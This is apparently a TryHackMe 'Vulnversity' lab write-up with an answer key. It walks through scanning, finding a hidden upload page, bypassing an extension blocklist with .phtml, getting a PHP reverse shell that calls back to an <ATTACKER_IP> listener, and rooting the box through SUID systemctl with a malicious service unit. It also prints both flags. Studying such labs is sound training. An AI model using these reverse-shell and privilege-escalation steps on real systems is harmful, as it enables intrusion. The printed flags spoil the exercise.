# Vulnversity

![109 Vulnversity](../assets/vulnversity.jpg)

- **Room:** https://tryhackme.com/room/vulnversity
- **Difficulty:** Easy
- **Duration:** 45 min
- **Type:** Guided Linux web-to-root machine — active recon, web app attacks, privilege escalation
- **Creator:** Not stated
- **Official description:** "Learn about active recon, web app attacks and privilege escalation."

## Learning objectives

- Run an Nmap service/version scan and read banners to identify the OS and the interesting services.
- Use Gobuster to brute-force web directories and find an unlinked upload page.
- Fuzz a file-upload extension filter with Burp Suite Intruder and bypass a blocklist.
- Upload and trigger a PHP reverse shell to get code execution as `www-data`.
- Enumerate SUID binaries and recognise a dangerous one.
- Abuse SUID `systemctl` with a malicious systemd unit to run commands as root.

## Tools used

OpenVPN (or AttackBox), Nmap, Gobuster, Burp Suite (Intruder), a PHP reverse shell (pentestmonkey's, linked from the room), Netcat, and standard Linux commands (`id`, `ls -la`, `cat`, `find`, `mktemp`, `systemctl`).

## Diagrams

### The attack chain — recon to root

```mermaid
flowchart LR
    A[Nmap -sV<br/>6 open ports] --> B[Apache on 3333<br/>Ubuntu]
    B --> C[Gobuster<br/>/internal/ upload form]
    C --> D[Burp Intruder<br/>.php blocked, .phtml allowed]
    D --> E[PHP reverse shell<br/>www-data]
    E --> F[/home/bill/user.txt<br/>user flag]
    E --> G[SUID audit<br/>/bin/systemctl]
    G --> H[Malicious .service unit<br/>ExecStart as root]
    H --> I[/root/root.txt<br/>root flag]
```

*Diagram: each stage sets up the next — a non-standard web port, a hidden upload page, a blocklist bypass, and finally a SUID service manager. Diagram created for this writeup.*

### Why the upload bypass and the SUID escalation work

```mermaid
flowchart TD
    A[Upload filter<br/>blocklist] --> B[.php rejected]
    A --> C[.phtml not blocklisted]
    C --> D[Apache still executes<br/>.phtml as PHP]
    D --> E[Reverse shell<br/>as www-data]
    E --> F[find SUID files]
    F --> G[/bin/systemctl<br/>setuid root]
    G --> H[Define + start a service<br/>systemd runs it as root]
    H --> I[Root command execution]
```

*Diagram: both flaws are trust-boundary mistakes — a blocklist that misses an executable extension, and a setuid bit on a binary whose whole job is starting root services. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP and `<ATTACKER_IP>` with your VPN/AttackBox (tun0) IP. Only scan targets you are authorised to test.

### 1. Deploy the machine

Connect to the TryHackMe network (OpenVPN or AttackBox), start the machine, and allow it 4–5 minutes to fully boot, as the room notes.

### 2. Reconnaissance with Nmap

```bash
nmap -sV <TARGET_IP>
```

Six open TCP ports:

```text
21/tcp   open  ftp         vsftpd 3.0.5
22/tcp   open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
139/tcp  open  netbios-ssn Samba smbd 4
445/tcp  open  netbios-ssn Samba smbd 4
3128/tcp open  http-proxy  Squid http proxy 4.10
3333/tcp open  http        Apache httpd 2.4.41 ((Ubuntu))
```

The web server is Apache on the non-standard port **3333** (easy to miss with a default top-1000 scan that stops early — scan thoroughly, including higher ports). The OpenSSH and Apache banners both say **Ubuntu**, which answers the OS question. The Squid proxy on 3128 reports version **4.10** on the current machine image (see the version note under the answers table — older writeups of this room show 3.5.12 from an earlier image, so trust your own scan banner).

Useful Nmap flags from this task: `-sV` version detection, `-p <x>` / `-p-` port selection (so `-p-400` scans ports 1–400, i.e. **400** ports), `-Pn` skip host discovery, `-A` OS + version + scripts, `-sC` default scripts, `-v` verbose, `-sU` UDP scan, `-sS` TCP SYN scan. (Related trivia: `-n` disables DNS resolution.)

### 3. Locating directories with Gobuster

Brute-force directories on the web server:

```bash
gobuster dir -u http://<TARGET_IP>:3333 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
# On the AttackBox the room suggests /usr/share/wordlists/dirbuster/directory-list-1.0.txt
```

Alongside ordinary asset folders (`/css`, `/js`, `/images`, `/fonts`) and a 403 `/server-status`, one result stands out:

```text
/internal             (Status: 301)
```

Browsing to `http://<TARGET_IP>:3333/internal/` shows a file **upload form** — functionality that is unlinked from the homepage but reachable by anyone who enumerates.

### 4. Compromise the web server — upload filter bypass

The form filters file extensions. Fuzz it with Burp Suite Intruder (Sniper attack) using a wordlist of PHP extensions:

```text
.php
.php3
.php4
.php5
.phtml
```

Intercept an upload, send it to Intruder, mark only the extension as the payload position, and compare response lengths. Plain **`.php` is blocked**, but **`.phtml` is allowed** — and Apache still executes `.phtml` as PHP. A blocklist has to anticipate every dangerous extension; it missed one.

Download the PHP reverse shell linked from the room, edit `$ip` to your tun0 IP (and `$port` to match your listener), and rename it:

```bash
# Edit php-reverse-shell.php: set $ip = '<ATTACKER_IP>'; $port = 1234;
mv php-reverse-shell.php php-reverse-shell.phtml

# Start the listener
nc -lvnp 1234
```

Upload `php-reverse-shell.phtml` through `/internal/`, then trigger it:

```bash
curl http://<TARGET_IP>:3333/internal/uploads/php-reverse-shell.phtml
# or browse to that URL
```

The listener catches a shell as the web server account:

```bash
id
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Look at the local users and read the user flag:

```bash
ls -la /home
cat /home/bill/user.txt
```

The user who manages the web server is **bill**, and his home directory is readable by `www-data`.

**Answer — user flag: `8bd7992fbe8a6ad22a63361004cfcedb`** (publicly printed in multiple walkthroughs; verify in lab with `cat /home/bill/user.txt`).

### 5. Privilege escalation — SUID systemctl

Search for SUID files (programs that run with their owner's privileges, here root):

```bash
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null
# equivalent: find / -perm -u=s -type f 2>/dev/null
```

Most results are expected (`sudo`, `passwd`, `su`, `mount`, `snap-confine`, …). One stands out: **`/bin/systemctl`** has the setuid bit (`-rwsr-xr-x`). `systemctl`'s job is to start services that systemd runs as root — so a SUID copy lets any user define and start a service whose command runs as root (the GTFOBins `systemctl` SUID technique).

Create a unit file in a writable directory whose `ExecStart` copies the root flag somewhere readable, then link and start it:

```bash
cd /tmp
TF=$(mktemp).service
cat > $TF << EOF
[Service]
Type=oneshot
ExecStart=/bin/sh -c "cat /root/root.txt > /tmp/output"
[Install]
WantedBy=multi-user.target
EOF
/bin/systemctl link $TF
/bin/systemctl enable --now $TF
cat /tmp/output
```

An equivalent variant makes `/bin/bash` SUID (`ExecStart=/bin/bash -c "chmod +s /bin/bash"`, then `/bin/bash -p` for a root shell) and reads the flag directly with `cat /root/root.txt`.

**Answer — root flag: `a58ff8579f0a9270368d33a9966c7fd5`** (publicly printed in multiple walkthroughs; verify in lab with `cat /root/root.txt` once root, or via `/tmp/output` above).

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | Deploy the machine. | No answer needed |
| 2 | There are many Nmap "cheatsheets" online that you can use too. | No answer needed |
| 2 | Scan the box; how many ports are open? | `6` |
| 2 | What version of the squid proxy is running on the machine? | `4.10` (current image — see note) |
| 2 | How many ports will Nmap scan if the flag **-p-400** was used? | `400` |
| 2 | What is the most likely operating system this machine is running? | `Ubuntu` |
| 2 | What port is the web server running on? | `3333` |
| 2 | It's essential to ensure you are always doing your reconnaissance thoroughly before progressing. Knowing all open services (which can all be points of exploitation) is very important, don't forget that ports on a higher range might be open, so constantly scan ports after 1000 (even if you leave checking in the background). | No answer needed |
| 2 | What is the flag for enabling verbose mode using Nmap? | `-v` |
| 3 | I have successfully configured Gobuster. | No answer needed |
| 3 | What is the directory that has an upload form page? | `/internal/` |
| 4 | What common file type you'd want to upload to exploit the server is blocked? Try a couple to find out. | `.php` |
| 4 | I understand the Burpsuite tool and its purpose during pentesting. | No answer needed |
| 4 | What extension is allowed after running the above exercise? | `.phtml` |
| 4 | While completing the above exercise, I have successfully downloaded the PHP reverse shell. | No answer needed |
| 4 | What is the name of the user who manages the webserver? | `bill` |
| 4 | What is the user flag? | `8bd7992fbe8a6ad22a63361004cfcedb` |
| 5 | On the system, search for all SUID files. Which file stands out? | `/bin/systemctl` |
| 5 | What is the root flag value? | `a58ff8579f0a9270368d33a9966c7fd5` |

Note: Verification — slug `vulnversity` confirmed on the official room page, and the questions above are the room's current Tasks 1–5 exactly as listed there. **Squid version caveat:** the machine image has been rebuilt since the room launched. Older writeups show Squid `3.5.12` with Apache 2.4.18, while current scans (2025–2026) show Squid `4.10` with Apache 2.4.41 and OpenSSH 8.2p1 on Ubuntu — so answer from your own `nmap -sV` banner; `4.10` is the current value. Both flag values are printed in full in multiple public walkthroughs and are reproduced above, with their `cat` paths given in the methodology so they can be verified in the lab. Details to preserve exactly: six ports (21, 22, 139, 445, 3128, 3333); upload directory `/internal/` with uploads landing in `/internal/uploads/`; `.php` blocked, `.phtml` allowed and executed; shell as `www-data`, web-server user `bill`; standout SUID file `/bin/systemctl`, exploited by linking and enabling a malicious `.service` unit.

## Key takeaways

- **Scan thoroughly, including high ports.** The whole attack hangs off Apache on 3333 and a Squid proxy on 3128 — services a shallow scan misses. Version banners (`-sV`) also answer the OS question for free.
- **Unlinked is not protected.** `/internal/` was hidden only by obscurity; one Gobuster run exposed an unauthenticated upload form. Sensitive functionality needs authentication, not secrecy.
- **Extension blocklists fail.** Blocking `.php` does nothing when Apache also executes `.phtml`. Allowlist the exact types you accept, verify real content type, rename uploads server-side, store them outside the web root, and disable script execution in the upload directory.
- **Uploaded files must never be web-executable.** Storing uploads under `/internal/uploads/` inside the web root turned a file upload into remote code execution as `www-data`.
- **Audit SUID binaries.** `systemctl` should never carry the setuid bit: anything that can start processes or edit files (`systemctl`, `find`, editors, interpreters) becomes a root shell when SUID-root. Check with `find / -perm -4000` and cross-reference GTFOBins.
- **Least privilege end to end.** The web process ran as unprivileged `www-data`, but a world-readable home directory leaked the user flag and one misconfigured binary handed over root — each layer needs its own check.

## Sources

- Official room: https://tryhackme.com/room/vulnversity
